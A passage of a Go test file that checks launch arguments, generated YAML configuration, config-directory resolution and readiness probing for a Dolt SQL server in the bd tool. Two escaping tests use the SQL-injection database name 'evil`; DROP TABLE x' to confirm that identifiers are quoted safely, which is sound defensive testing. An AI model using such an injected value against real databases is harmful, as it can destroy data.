	args := buildDoltServerArgs("127.0.0.1", 3308, 0, false, "")
	if indexOf(args, "--prof") >= 0 {
		t.Errorf("non-debug args should not contain --prof: %v", args)
	}
	if indexOf(args, "--prof-path") >= 0 {
		t.Errorf("non-debug args should not contain --prof-path: %v", args)
	}
	logLevel, ok := findLogLevel(args)
	if !ok {
		t.Fatalf("missing --loglevel in non-debug args: %v", args)
	}
	if logLevel == "debug" {
		t.Errorf("non-debug mode must not use --loglevel=debug; got: %v", args)
	}
}

func TestStartupProofUsesReadyLineWithoutListenerOwnership(t *testing.T) {
	original := listenerOwnershipChecked
	t.Cleanup(func() { listenerOwnershipChecked = original })

	listenerOwnershipChecked = false
	if got := serverLogLevel(false); got != "info" {
		t.Fatalf("serverLogLevel(false) = %q, want info", got)
	}
	args := buildDoltServerArgs("127.0.0.1", 3308, 0, false, "")
	if got, ok := findLogLevel(args); !ok || got != "info" {
		t.Fatalf("buildDoltServerArgs log level = %q, want info (args %v)", got, args)
	}
	body, err := buildDoltServerYAMLConfig("127.0.0.1", 3308, 0, false, "/tmp/.doltcfg", "/tmp/dolt-server-files", true)
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := servercfg.NewYamlConfig(body)
	if err != nil {
		t.Fatal(err)
	}
	if got := string(cfg.LogLevel()); got != "info" {
		t.Fatalf("YAML LogLevel = %q, want info", got)
	}
	if !startupReadyLineLogged(false) {
		t.Fatal("startupReadyLineLogged(false) = false without listener ownership proof")
	}

	listenerOwnershipChecked = true
	if got := serverLogLevel(false); got != doltServerLogLevel {
		t.Errorf("serverLogLevel(false) with listener ownership = %q, want %q", got, doltServerLogLevel)
	}
	if startupReadyLineLogged(false) {
		t.Error("startupReadyLineLogged(false) = true with listener ownership proof")
	}
}

func TestBuildDoltServerArgs_RemotesAPI(t *testing.T) {
	args := buildDoltServerArgs("127.0.0.1", 3308, 8081, false, "")
	idx := indexOf(args, "--remotesapi-port")
	if idx < 0 || idx+1 >= len(args) || args[idx+1] != "8081" {
		t.Fatalf("configured remotesapi flag missing or wrong: %v", args)
	}
}

func TestVerifyRemotesAPIState(t *testing.T) {
	if _, err := verifyRemotesAPIState(
		&Config{RemotesAPIPort: 3308},
		&State{Running: true, PID: 41, Port: 3308},
	); err == nil || !strings.Contains(err.Error(), "distinct") {
		t.Fatalf("equal SQL/remotesapi verification = %v, want distinct-port error", err)
	}

	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := listener.Addr().(*net.TCPAddr).Port
	state := &State{Running: true, PID: 42, Port: 3308}
	got, err := verifyRemotesAPIState(&Config{RemotesAPIPort: port}, state)
	if err != nil {
		t.Fatal(err)
	}
	if got.RemotesAPIPort != port {
		t.Fatalf("state remotesapi port = %d, want %d", got.RemotesAPIPort, port)
	}
	_ = listener.Close()
	if _, err := verifyRemotesAPIState(&Config{RemotesAPIPort: port}, state); err == nil ||
		!strings.Contains(err.Error(), "bd dolt stop && bd dolt start") {
		t.Fatalf("unreachable remotesapi verification = %v, want stop/start-required error", err)
	}
}

// TestBuildDoltServerYAMLConfig verifies the --config counterpart to
// buildDoltServerArgs: it must round-trip through Dolt's own YAML loader
// with the same host/port/log-level as the CLI-flag form, plus
// auto_gc_behavior.archive_level: 0 (the actual Snappy-GC fix,
// gastownhall/beads#4986) and auto-GC left enabled, plus cfg_dir set to the
// caller-resolved value (gastownhall/beads#4986 round 2: --config mode
// skips Dolt's own .doltcfg discovery, so this must be set explicitly), plus
// behavior.dolt_transaction_commit left off (gastownhall/beads#4443:
// docs/architecture/dolt.md tells users bd does not turn it on;
// TestLifecycle_SharedServerSQLCommitSurvivesKill checks the running server,
// but only where Dolt-backed integration tests run), plus
// system_variables.secure_file_priv set to the caller's directory: Dolt's
// default "" lets SQL read and write any file the server process can reach
// (TestLifecycle_ManagedServerConfinesSQLFileAccess checks the running
// server, in the same tier).
func TestBuildDoltServerYAMLConfig(t *testing.T) {
	body, err := buildDoltServerYAMLConfig("127.0.0.1", 54321, 8081, false, "/tmp/some/.doltcfg", "/tmp/some/dolt-server-files", true)
	if err != nil {
		t.Fatalf("buildDoltServerYAMLConfig: %v", err)
	}

	cfg, err := servercfg.NewYamlConfig(body)
	if err != nil {
		t.Fatalf("servercfg.NewYamlConfig could not parse generated config: %v\nconfig:\n%s", err, body)
	}
	if got := cfg.Host(); got != "127.0.0.1" {
		t.Errorf("Host = %q, want %q", got, "127.0.0.1")
	}
	if got := cfg.Port(); got != 54321 {
		t.Errorf("Port = %d, want %d", got, 54321)
	}
	if got := cfg.RemotesapiPort(); got == nil || *got != 8081 {
		t.Errorf("RemotesapiPort = %v, want 8081", got)
	}

	if got := string(cfg.LogLevel()); got != serverLogLevel(false) {
		t.Errorf("LogLevel = %q, want %q", got, serverLogLevel(false))
	}
	if got := cfg.CfgDir(); got != "/tmp/some/.doltcfg" {
		t.Errorf("CfgDir = %q, want %q", got, "/tmp/some/.doltcfg")
	}
	if cfg.DoltTransactionCommit() {
		t.Error("DoltTransactionCommit = true, want false: every SQL transaction would become its own Dolt commit")
	}
	if got := cfg.SystemVars()["secure_file_priv"]; got != "/tmp/some/dolt-server-files" {
		t.Errorf("system_variables.secure_file_priv = %#v, want %q\nconfig:\n%s", got, "/tmp/some/dolt-server-files", body)
	}

	gc := cfg.AutoGCBehavior()
	if gc == nil {
		t.Fatal("AutoGCBehavior is nil; expected archive_level: 0 to be set")
	}
	if got := gc.ArchiveLevel(); got != 0 {
		t.Errorf("ArchiveLevel = %d, want 0 (Snappy, not zstd)", got)
	}
	if !gc.Enable() {
		t.Error("auto-GC must remain enabled; only the archive level should change")
	}
}

// TestFlagLaunchInfoNamesWhatTheProbeDecides pins the line Start prints
// when it could not confirm the dolt version: the dolt that reaches it is one
// whose version bd could not read (an old one is refused first), so the line
// must not call it old. The server is still launched from its generated
// config, so the line must not say secure_file_priv is unset.
func TestFlagLaunchInfoNamesWhatTheProbeDecides(t *testing.T) {
	line := flagLaunchInfo("/opt/dolt/bin/dolt")
	for _, want := range []string{"/opt/dolt/bin/dolt", MinDoltVersionForArchiveLevelConfig, "could not confirm", "zstd archives", "archive_level"} {
		if !strings.Contains(line, want) {
			t.Errorf("info line lacks %q:\n%s", want, line)
		}
	}
	for _, not := range []string{"predates", "secure_file_priv is not set", "command-line flags"} {
		if strings.Contains(line, not) {
			t.Errorf("info line says %q:\n%s", not, line)
		}
	}
	if !strings.HasSuffix(line, "\n") || strings.Count(line, "\n") != 1 {
		t.Errorf("info line is not one line:\n%q", line)
	}
}

// TestBuildDoltServerYAMLConfig_DoublesADollar: Dolt expands placeholders in
// the config, so a '$' in the directory is written doubled and read back as
// itself.
func TestBuildDoltServerYAMLConfig_DoublesADollar(t *testing.T) {
	const dir = "/home/a$b${X}/files"
	body, err := buildDoltServerYAMLConfig("127.0.0.1", 54321, 0, false, "/tmp/.doltcfg", dir, true)
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "c.yaml")
	if err := os.WriteFile(path, body, 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, err := servercfg.YamlConfigFromFile(filesys.LocalFS, path)
	if err != nil {
		t.Fatalf("dolt cannot read the config: %v\n%s", err, body)
	}
	if got := cfg.SystemVars()["secure_file_priv"]; got != dir {
		t.Errorf("dolt reads secure_file_priv = %v, want %s", got, dir)
	}
}

// TestBuildDoltServerYAMLConfig_WithoutArchiveLevelStillConfines: when the
// version probe fails, the generated config leaves out archive_level and
// still sets secure_file_priv.
func TestBuildDoltServerYAMLConfig_WithoutArchiveLevelStillConfines(t *testing.T) {
	body, err := buildDoltServerYAMLConfig("127.0.0.1", 54321, 0, false, "/tmp/some/.doltcfg", "/tmp/some/dolt-server-files", false)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(body), "archive_level") {
		t.Errorf("config carries archive_level:\n%s", body)
	}
	cfg, err := servercfg.NewYamlConfig(body)
	if err != nil {
		t.Fatal(err)
	}
	if got := cfg.SystemVars()["secure_file_priv"]; got != "/tmp/some/dolt-server-files" {
		t.Errorf("secure_file_priv = %v, want /tmp/some/dolt-server-files", got)
	}
}

// TestBuildDoltServerYAMLConfig_DebugLogLevel asserts debug mode raises the
// YAML config's log level the same way buildDoltServerArgs does for the
// CLI-flag form.
func TestBuildDoltServerYAMLConfig_DebugLogLevel(t *testing.T) {
	body, err := buildDoltServerYAMLConfig("127.0.0.1", 54321, 0, true, "/tmp/some/.doltcfg", "/tmp/some/dolt-server-files", true)
	if err != nil {
		t.Fatalf("buildDoltServerYAMLConfig: %v", err)
	}
	cfg, err := servercfg.NewYamlConfig(body)
	if err != nil {
		t.Fatalf("servercfg.NewYamlConfig: %v", err)
	}
	if got := string(cfg.LogLevel()); got != "debug" {
		t.Errorf("debug mode LogLevel = %q, want %q", got, "debug")
	}
}

// physicalTempDir returns t.TempDir() with symlinks resolved. resolveCfgDir
// deliberately normalizes doltDir via filepath.EvalSymlinks, and on macOS
// t.TempDir() lives under /var/folders which is a symlink to
// /private/var/folders — expected paths must be built from the physical
// root or the comparison fails on that platform alone.
func physicalTempDir(t *testing.T) string {
	t.Helper()
	dir, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatalf("EvalSymlinks(t.TempDir()): %v", err)
	}
	return dir
}

// TestResolveCfgDir_NeitherExists is the common case: no parent or
// data-dir .doltcfg found on disk, so resolveCfgDir must default to
// dataDir/.doltcfg — matching Dolt's own flag-mode default ("Assign the one
// that exists, defaults to current if neither exist" in setupDoltConfig).
func TestResolveCfgDir_NeitherExists(t *testing.T) {
	doltDir := filepath.Join(physicalTempDir(t), "dolt")
	if err := os.MkdirAll(doltDir, 0o755); err != nil {
		t.Fatalf("mkdir doltDir: %v", err)
	}

	got, err := resolveCfgDir(doltDir)
	if err != nil {
		t.Fatalf("resolveCfgDir: %v", err)
	}
	want, err := filepath.Abs(filepath.Join(doltDir, doltCfgDirName))
	if err != nil {
		t.Fatalf("filepath.Abs: %v", err)
	}
	if got != want {
		t.Errorf("resolveCfgDir = %q, want %q", got, want)
	}
}

// TestResolveCfgDir_ParentExists is the actual bug this fix addresses: a
// legacy deployment previously run in CLI-flag mode discovered a parent
// ../.doltcfg (holding privileges.db/branch_control.db). --config mode
// would otherwise silently ignore it; resolveCfgDir must find it and point
// cfg_dir there instead of a fresh dataDir/.doltcfg.
func TestResolveCfgDir_ParentExists(t *testing.T) {
	root := physicalTempDir(t)
	doltDir := filepath.Join(root, "dolt")
	if err := os.MkdirAll(doltDir, 0o755); err != nil {
		t.Fatalf("mkdir doltDir: %v", err)
	}
	parentCfg := filepath.Join(root, doltCfgDirName)
	if err := os.MkdirAll(parentCfg, 0o755); err != nil {
		t.Fatalf("mkdir parent .doltcfg: %v", err)
	}
	// Seed it so this test would fail loudly if resolution pointed elsewhere.
	if err := os.WriteFile(filepath.Join(parentCfg, "privileges.db"), []byte("x"), 0o600); err != nil {
		t.Fatalf("seed privileges.db: %v", err)
	}

	got, err := resolveCfgDir(doltDir)
	if err != nil {
		t.Fatalf("resolveCfgDir: %v", err)
	}
	want, err := filepath.Abs(parentCfg)
	if err != nil {
		t.Fatalf("filepath.Abs: %v", err)
	}
	if got != want {
		t.Errorf("resolveCfgDir = %q, want parent %q (existing users/branch-control must not be abandoned)", got, want)
	}
}

// TestResolveCfgDir_CurrentExists asserts a data-dir .doltcfg (no parent
// one) resolves to itself, matching flag-mode's "look in data directory"
// branch.
func TestResolveCfgDir_CurrentExists(t *testing.T) {
	root := physicalTempDir(t)
	doltDir := filepath.Join(root, "dolt")
	if err := os.MkdirAll(doltDir, 0o755); err != nil {
		t.Fatalf("mkdir doltDir: %v", err)
	}
	currCfg := filepath.Join(doltDir, doltCfgDirName)
	if err := os.MkdirAll(currCfg, 0o755); err != nil {
		t.Fatalf("mkdir data-dir .doltcfg: %v", err)
	}

	got, err := resolveCfgDir(doltDir)
	if err != nil {
		t.Fatalf("resolveCfgDir: %v", err)
	}
	want, err := filepath.Abs(currCfg)
	if err != nil {
		t.Fatalf("filepath.Abs: %v", err)
	}
	if got != want {
		t.Errorf("resolveCfgDir = %q, want %q", got, want)
	}
}

// TestResolveCfgDir_BothExistIsAmbiguous mirrors Dolt's own
// ErrMultipleDoltCfgDirs case: resolveCfgDir must refuse to guess when both
// a parent and a data-dir .doltcfg exist, rather than silently picking one
// and risking the same class of silent data loss this fix exists to
// prevent.
func TestResolveCfgDir_BothExistIsAmbiguous(t *testing.T) {
	root := t.TempDir()
	doltDir := filepath.Join(root, "dolt")
	if err := os.MkdirAll(doltDir, 0o755); err != nil {
		t.Fatalf("mkdir doltDir: %v", err)
	}
	if err := os.MkdirAll(filepath.Join(root, doltCfgDirName), 0o755); err != nil {
		t.Fatalf("mkdir parent .doltcfg: %v", err)
	}
	if err := os.MkdirAll(filepath.Join(doltDir, doltCfgDirName), 0o755); err != nil {
		t.Fatalf("mkdir data-dir .doltcfg: %v", err)
	}

	_, err := resolveCfgDir(doltDir)
	if err == nil {
		t.Fatal("resolveCfgDir: expected an error when both parent and data-dir .doltcfg exist, got nil")
	}
	if !errors.Is(err, ErrMultipleDoltCfgDirs) {
		t.Errorf("resolveCfgDir error = %v, want errors.Is(_, ErrMultipleDoltCfgDirs)", err)
	}
}

// TestResolveCfgDir_FileNotDirIgnored asserts a plain file named .doltcfg
// (not a directory) is not mistaken for a real .doltcfg dir — matches
// Dolt's own dEnv.FS.Exists(...) check, which also requires isDir.
func TestResolveCfgDir_FileNotDirIgnored(t *testing.T) {
	root := physicalTempDir(t)
	doltDir := filepath.Join(root, "dolt")
	if err := os.MkdirAll(doltDir, 0o755); err != nil {
		t.Fatalf("mkdir doltDir: %v", err)
	}
	// A stray file (not a dir) named .doltcfg next to doltDir must be ignored.
	if err := os.WriteFile(filepath.Join(root, doltCfgDirName), []byte("not a directory"), 0o600); err != nil {
		t.Fatalf("write stray file: %v", err)
	}

	got, err := resolveCfgDir(doltDir)
	if err != nil {
		t.Fatalf("resolveCfgDir: %v", err)
	}
	want, err := filepath.Abs(filepath.Join(doltDir, doltCfgDirName))
	if err != nil {
		t.Fatalf("filepath.Abs: %v", err)
	}
	if got != want {
		t.Errorf("resolveCfgDir = %q, want default %q (stray non-dir file must be ignored)", got, want)
	}
}

// TestResolveCfgDir_SymlinkedDataDirFindsPhysicalParent covers the round-3
// verification finding (gastownhall/beads#4986): filepath.Join(doltDir,
// "..", ...) cleans ".." lexically, without touching the filesystem. If
// doltDir is itself a symlink, that yields the symlink's own lexical
// parent directory — not the physical parent of whatever directory the
// symlink actually points at. But the real `dolt` child process's own
// "../.doltcfg" lookup is a bare relative path resolved against its
// actual, kernel-tracked cwd, which chdir into a symlink resolves
// PHYSICALLY on Linux. A naive lexical join therefore misses a parent
// .doltcfg that sits next to the physical target directory, silently
// falling back to a fresh $data_dir/.doltcfg — the exact data-loss
// scenario this whole fix exists to prevent.
//
// Layout:
//
//	<root>/physical/parent/target/          (the real data directory)
//	<root>/physical/parent/.doltcfg/         (the REAL parent .doltcfg)
//	<root>/lexical/doltlink -> .../target    (symlink passed as doltDir)
//
// A lexically-parent-of-the-symlink directory (<root>/lexical/.doltcfg) is
// deliberately never created, so a buggy lexical resolution would find
// nothing there and fall through to the (also nonexistent, but still
// wrong) default $data_dir/.doltcfg instead of the real one.
func TestResolveCfgDir_SymlinkedDataDirFindsPhysicalParent(t *testing.T) {
	root := t.TempDir()

	physicalParent := filepath.Join(root, "physical", "parent")
	physicalTarget := filepath.Join(physicalParent, "target")
	if err := os.MkdirAll(physicalTarget, 0o755); err != nil {
		t.Fatalf("mkdir physical target: %v", err)
	}
	physicalCfgDir := filepath.Join(physicalParent, doltCfgDirName)
	if err := os.MkdirAll(physicalCfgDir, 0o755); err != nil {
		t.Fatalf("mkdir physical .doltcfg: %v", err)
	}
	// Seed it so this test would fail loudly if resolution missed it.
	if err := os.WriteFile(filepath.Join(physicalCfgDir, "privileges.db"), []byte("x"), 0o600); err != nil {
		t.Fatalf("seed privileges.db: %v", err)
	}

	lexicalDir := filepath.Join(root, "lexical")
	if err := os.MkdirAll(lexicalDir, 0o755); err != nil {
		t.Fatalf("mkdir lexical dir: %v", err)
	}
	symlinkedDoltDir := filepath.Join(lexicalDir, "doltlink")
	if err := os.Symlink(physicalTarget, symlinkedDoltDir); err != nil {
		t.Skipf("symlink not supported on this platform: %v", err)
	}

	got, err := resolveCfgDir(symlinkedDoltDir)
	if err != nil {
		t.Fatalf("resolveCfgDir: %v", err)
	}

	wantPhysical, err := filepath.EvalSymlinks(physicalCfgDir)
	if err != nil {
		t.Fatalf("filepath.EvalSymlinks(physicalCfgDir): %v", err)
	}
	want, err := filepath.Abs(wantPhysical)
	if err != nil {
		t.Fatalf("filepath.Abs: %v", err)
	}

	if got != want {
		t.Errorf("resolveCfgDir(%q) = %q, want the PHYSICAL parent .doltcfg %q "+
			"(existing users/branch-control must not be abandoned behind a symlinked data dir)",
			symlinkedDoltDir, got, want)
	}

	// Sanity: the naive lexical join must NOT be what we got, or this test
	// would pass vacuously against a regression.
	lexicalWrong := filepath.Join(lexicalDir, doltCfgDirName)
	if got == lexicalWrong {
		t.Errorf("resolveCfgDir resolved to the lexical-parent-of-the-symlink %q, "+
			"not the physical parent — this is the exact bug this test guards against", lexicalWrong)
	}
}

// TestBuildDoltServerArgsWithConfig mirrors TestBuildDoltServerArgs_DebugMode
// for the --config launch form: --prof/--prof-path must still precede
// sql-server (top-level dolt flags), and --config must carry the path
// unmodified. Per Dolt's own sql-server docs, --config causes all other
// sql-server flags (host/port/log-level) to be ignored, so this form MUST
// NOT also pass -H/-P/--loglevel.
func TestBuildDoltServerArgsWithConfig(t *testing.T) {
	t.Run("non-debug", func(t *testing.T) {
		args := buildDoltServerArgsWithConfig("/tmp/dolt-server-config.yaml", false, "")
		if len(args) == 0 || args[0] != "sql-server" {
			t.Fatalf("args[0] = %q, want %q; full args: %v", firstOrEmpty(args), "sql-server", args)
		}
		cfgIdx := indexOf(args, "--config")
		if cfgIdx < 0 || cfgIdx+1 >= len(args) {
			t.Fatalf("missing --config <path> in args: %v", args)
		}
		if got := args[cfgIdx+1]; got != "/tmp/dolt-server-config.yaml" {
			t.Errorf("--config value = %q, want %q", got, "/tmp/dolt-server-config.yaml")
		}
		for _, flag := range []string{"-H", "-P", "--loglevel"} {
			if indexOf(args, flag) >= 0 {
				t.Errorf("--config mode must not also pass %s (Dolt ignores it, and its presence is misleading): %v", flag, args)
			}
		}
	})

	t.Run("debug mode places --prof before sql-server", func(t *testing.T) {
		const profDir = "/tmp/test-pprof"
		args := buildDoltServerArgsWithConfig("/tmp/dolt-server-config.yaml", true, profDir)
		subIdx := indexOf(args, "sql-server")
		if subIdx < 0 {
			t.Fatalf("missing sql-server in args: %v", args)
		}
		profIdx := indexOf(args, "--prof")
		if profIdx < 0 || profIdx >= subIdx {
			t.Fatalf("--prof must precede sql-server; got: %v", args)
		}
		pathIdx := indexOf(args, "--prof-path")
		if pathIdx < 0 || pathIdx >= subIdx {
			t.Fatalf("--prof-path must precede sql-server; got: %v", args)
		}
		if got := args[pathIdx+1]; got != profDir {
			t.Errorf("--prof-path value = %q, want %q", got, profDir)
		}
	})
}

func TestDoltServerConfigPath(t *testing.T) {
	got := doltServerConfigPath("/tmp/some/.beads")
	want := filepath.Join("/tmp/some/.beads", "dolt-server-config.yaml")
	if got != want {
		t.Errorf("doltServerConfigPath = %q, want %q", got, want)
	}
}

// TestStateFilePaths_IncludesGeneratedConfig guards against the generated
// sql-server config leaking as an untracked leftover after Stop/RemoveState.
func TestStateFilePaths_IncludesGeneratedConfig(t *testing.T) {
	paths := StateFilePaths("/tmp/some/.beads")
	if indexOf(paths, doltServerConfigPath("/tmp/some/.beads")) < 0 {
		t.Errorf("StateFilePaths does not include the generated sql-server config; got: %v", paths)
	}
}

func TestWaitForReady(t *testing.T) {
	// Allocate an ephemeral port, then release it so we can re-bind later.
	tmpListener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("could not allocate ephemeral port: %v", err)
	}
	addr := tmpListener.Addr().(*net.TCPAddr)
	host := "127.0.0.1"
	port := addr.Port
	if err := tmpListener.Close(); err != nil {
		t.Fatalf("could not release ephemeral port: %v", err)
	}

	// Spawn a goroutine that delays binding the port. This simulates a
	// "slow server" -- the TCP listener is not yet bound when the readiness probe
	// is first called. Once bound, each accepted connection is sent a fake
	// MySQL handshake greeting so the readiness probe's post-F7 "must be greeted,
	// not just accepted" check is satisfiable.
	bindAfter := 200 * time.Millisecond
	listenerReady := make(chan net.Listener, 1)
	go func() {
		time.Sleep(bindAfter)
		ln, listenErr := net.Listen("tcp", net.JoinHostPort(host, strconv.Itoa(port)))
		if listenErr != nil {
			close(listenerReady)
			return
		}
		go func() {
			for {
				conn, acceptErr := ln.Accept()
				if acceptErr != nil {
					return
				}
				go func(c net.Conn) {
					_, _ = c.Write([]byte{0x08, 0x00, 0x00, 0x00, 0x0a, 0x0a, 0x0a, 0x0a, 0x0a, 0x0a, 0x0a, 0x0a})
					_ = c.Close()
				}(conn)
			}
		}()
		listenerReady <- ln
	}()
	t.Cleanup(func() {
		ln, ok := <-listenerReady
		if ok && ln != nil {
			_ = ln.Close()
		}
	})

	// NOTE: subtests must run in declaration order (the default for
	// non-parallel subtests). "times out" runs before the goroutine binds
	// the port; "succeeds" runs after.
	t.Run("times out when server not ready in time", func(t *testing.T) {
		// 50ms is well under the 200ms bind delay, so this MUST time out.
		if err := awaitGreeting(host, port, 50*time.Millisecond); err == nil {
			t.Errorf("expected timeout error, got nil")
		}
	})

	t.Run("succeeds when server becomes ready in time", func(t *testing.T) {
		// 2 seconds is well over the remaining bind delay; gives comfortable margin.
		if err := awaitGreeting(host, port, 2*time.Second); err != nil {
			t.Errorf("expected nil error, got: %v", err)
		}
	})
}

// TestDoltServerLogLevelConstant pins doltServerLogLevel to a non-chatty
// value. It complements TestBuildDoltServerArgs by guarding the constant
// directly, so a refactor that stops calling buildDoltServerArgs cannot
// silently regress the fix.
func TestDoltServerLogLevelConstant(t *testing.T) {
	switch doltServerLogLevel {
	case "warning", "error", "fatal":
		// ok — these all suppress INFO-level NewConnection noise.
	default:
		t.Errorf("doltServerLogLevel = %q; must be one of "+
			"warning/error/fatal to suppress NewConnection/ConnectionClosed "+
			"log spam (see dolt-connection-log-verbosity field report)",
			doltServerLogLevel)
	}
}

// indexOf returns the index of the first occurrence of needle in haystack,
// or -1 if not found. Local helper to keep the test self-contained.
func indexOf(haystack []string, needle string) int {
	for i, s := range haystack {
		if s == needle {
			return i
		}
	}
	return -1
}

// findLogLevel extracts the value of a --loglevel=<v> or --loglevel <v>
// flag from argv. Returns the value and true if found.
func findLogLevel(args []string) (string, bool) {
	const prefix = "--loglevel="
	for i, a := range args {
		if strings.HasPrefix(a, prefix) {
			return strings.TrimPrefix(a, prefix), true
		}
		if a == "--loglevel" && i+1 < len(args) {
			return args[i+1], true
		}
		// Short form -l <level>
		if a == "-l" && i+1 < len(args) {
			return args[i+1], true
		}
	}
	return "", false
}

func firstOrEmpty(s []string) string {
	if len(s) == 0 {
		return ""
	}
	return s[0]
}

func TestGlobalDatabaseConstants(t *testing.T) {
	if GlobalDatabaseName == "" {
		t.Error("GlobalDatabaseName must not be empty")
	}
	if GlobalDatabaseName != "beads_global" {
		t.Errorf("GlobalDatabaseName = %q, want %q", GlobalDatabaseName, "beads_global")
	}
	if GlobalIssuePrefix == "" {
		t.Error("GlobalIssuePrefix must not be empty")
	}
	if GlobalIssuePrefix != "global" {
		t.Errorf("GlobalIssuePrefix = %q, want %q", GlobalIssuePrefix, "global")
	}
	if GlobalProjectID == "" {
		t.Error("GlobalProjectID must not be empty")
	}
	if GlobalProjectID != "00000000-0000-0000-0000-000000000000" {
		t.Errorf("GlobalProjectID = %q, want sentinel UUID", GlobalProjectID)
	}
}

func TestEnsureGlobalDatabase_ServerNotReachable(t *testing.T) {
	// EnsureGlobalDatabase should return an error when the server is not reachable.
	err := EnsureGlobalDatabase("127.0.0.1", 19999, "root", "")
	if err == nil {
		t.Error("expected error when server is not reachable")
	}
}

// TestExternalNonLocalhostHost_GH3518 covers the helper that drives the
// host-aware error-message branching in EnsureRunning. When the
// configured Dolt server is non-localhost, EnsureRunning's "external
// server unreachable" path now suggests verifying the external server
// rather than running `bd dolt start` (which would not help).
func TestExternalNonLocalhostHost_GH3518(t *testing.T) {
	t.Run("env host non-localhost returns (host, true)", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SERVER_HOST", "192.0.2.10")
		// IsDoltServerMode now infers from non-localhost host (GH#3545)
		// so we don't need to set BEADS_DOLT_SERVER_MODE here — that's
		// the whole point of the sibling fix.
		config.ResetForTesting()
		dir := t.TempDir()

		host, ok := externalNonLocalhostHost(dir)
		if !ok {
			t.Fatalf("externalNonLocalhostHost: ok=false, want true")
		}
		if host != "192.0.2.10" {
			t.Errorf("host = %q, want 192.0.2.10", host)
		}
	})

	t.Run("env host localhost returns (\"\", false)", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SERVER_HOST", "localhost")
		config.ResetForTesting()
		dir := t.TempDir()

		host, ok := externalNonLocalhostHost(dir)
		if ok {
			t.Errorf("externalNonLocalhostHost: ok=true, want false (host=%q)", host)
		}
	})

	t.Run("env host 127.0.0.1 returns (\"\", false)", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SERVER_HOST", "127.0.0.1")
		config.ResetForTesting()
		dir := t.TempDir()

		_, ok := externalNonLocalhostHost(dir)
		if ok {
			t.Error("externalNonLocalhostHost: ok=true, want false for 127.0.0.1")
		}
	})

	t.Run("metadata.json DoltServerHost non-localhost + dolt_mode server returns (host, true)", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SERVER_HOST", "")
		config.ResetForTesting()
		dir := t.TempDir()
		metaCfg := &configfile.Config{
			Backend:        configfile.BackendDolt,
			DoltMode:       configfile.DoltModeServer,
			DoltServerHost: "10.0.0.5",
		}
		if err := metaCfg.Save(dir); err != nil {
			t.Fatal(err)
		}

		host, ok := externalNonLocalhostHost(dir)
		if !ok {
			t.Fatalf("externalNonLocalhostHost: ok=false, want true")
		}
		if host != "10.0.0.5" {
			t.Errorf("host = %q, want 10.0.0.5", host)
		}
	})

	t.Run("no config returns (\"\", false)", func(t *testing.T) {
		t.Setenv("BEADS_DOLT_SERVER_HOST", "")
		config.ResetForTesting()
		dir := t.TempDir()
		// No metadata.json — configfile.Load returns nil cfg, no error.
		// (Or an error; either way, helper returns false.)

		_, ok := externalNonLocalhostHost(dir)
		if ok {
			t.Error("externalNonLocalhostHost: ok=true, want false for empty beadsDir")
		}
	})

	t.Run("non-server mode does NOT yield external", func(t *testing.T) {
		// Force backend off-dolt to exercise the !IsDoltServerMode
		// gate. On this codebase GetBackend() recognizes "sqlite" as
		// a distinct registered backend (BackendSQLite), unlike the
		// GH#3563 reference PR where GetBackend() normalized any
		// input back to BackendDolt — so here the backend gate at
		// the top of IsDoltServerMode fires and short-circuits
		// *before* env-host inference is ever consulted, regardless
		// of BEADS_DOLT_SERVER_HOST. Pin current behavior so future
		// changes to the gate are intentional.
		t.Setenv("BEADS_DOLT_SERVER_HOST", "192.0.2.10")
		t.Setenv("BEADS_DOLT_SERVER_MODE", "")
		config.ResetForTesting()
		dir := t.TempDir()
		metaCfg := &configfile.Config{
			Backend:  "sqlite",
			DoltMode: "embedded",
		}
		if err := metaCfg.Save(dir); err != nil {
			t.Fatal(err)
		}
		host, ok := externalNonLocalhostHost(dir)
		if ok {
			t.Errorf("with backend=sqlite, externalNonLocalhostHost should be false (backend gate precedes host inference); got ok=true host=%q", host)
		}
	})
}

func TestDoltStatusQuery(t *testing.T) {
	tests := []struct {
		name   string
		dbName string
		want   string
	}{
		{"plain", "beads_x", "SELECT COUNT(*) > 0 FROM `beads_x`.dolt_status"},
		{"backtick", "evil`; DROP TABLE x", "SELECT COUNT(*) > 0 FROM `evil``; DROP TABLE x`.dolt_status"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := doltStatusQuery(tt.dbName); got != tt.want {
				t.Errorf("doltStatusQuery(%q) = %q, want %q", tt.dbName, got, tt.want)
			}
		})
	}
}

func TestUseDatabaseStatement(t *testing.T) {
	tests := []struct {
		name   string
		dbName string
		want   string
	}{
		{"plain", "beads_x", "USE `beads_x`"},
		{"backtick", "evil`; DROP TABLE x", "USE `evil``; DROP TABLE x`"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := useDatabaseStatement(tt.dbName); got != tt.want {
				t.Errorf("useDatabaseStatement(%q) = %q, want %q", tt.dbName, got, tt.want)
			}
		})
	}
}

// namedPortRefusalEnv clears every setting that classifies a workspace's
// server, so each case names exactly the one it is about.
func namedPortRefusalEnv(t *testing.T) {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("BEADS_SHARED_SERVER_DIR", filepath.Join(home, "shared-server"))
	for _, name := range []string{
		"BEADS_DOLT_SERVER_MODE", "BEADS_DOLT_SHARED_SERVER", "BEADS_DOLT_SERVER_HOST",
		"BEADS_DOLT_SERVER_PORT", "BEADS_DOLT_PORT", "BEADS_DOLT_AUTO_START",
	} {
		t.Setenv(name, "")
	}
	config.ResetForTesting()
	t.Cleanup(config.ResetForTesting)
}

func namedPortServerWorkspace(t *testing.T, metadataPort int) string {
	t.Helper()
	dir := t.TempDir()
	cfg := configfile.DefaultConfig()
	cfg.Backend = configfile.BackendDolt
	cfg.DoltMode = configfile.DoltModeServer
	cfg.DoltServerPort = metadataPort
	if err := cfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	return dir
